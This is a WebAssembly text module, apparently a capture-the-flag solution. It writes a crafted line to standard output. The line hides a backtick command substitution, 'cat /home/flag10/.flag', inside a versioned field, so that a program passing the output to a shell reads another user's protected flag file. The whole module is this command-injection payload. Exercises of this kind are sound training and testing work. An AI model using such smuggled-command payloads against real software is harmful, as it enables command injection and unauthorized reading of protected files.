(module
    (import "wasi_snapshot_preview1" "fd_write"
        (func $fd_write (param i32 i32 i32 i32) (result i32)
        )
    )

    (memory (export "memory") 1)
    (data (i32.const 8) "v1:`cat /home/flag10/.flag >&2 711`:fcec7b4b\n")

    (func (export "_start")
        i32.const 0
        i32.const 8
        i32.store

        i32.const 4
        i32.const 45
        i32.store

        i32.const 1
        i32.const 0
        i32.const 1
        i32.const 100
        call $fd_write
        drop
    )
)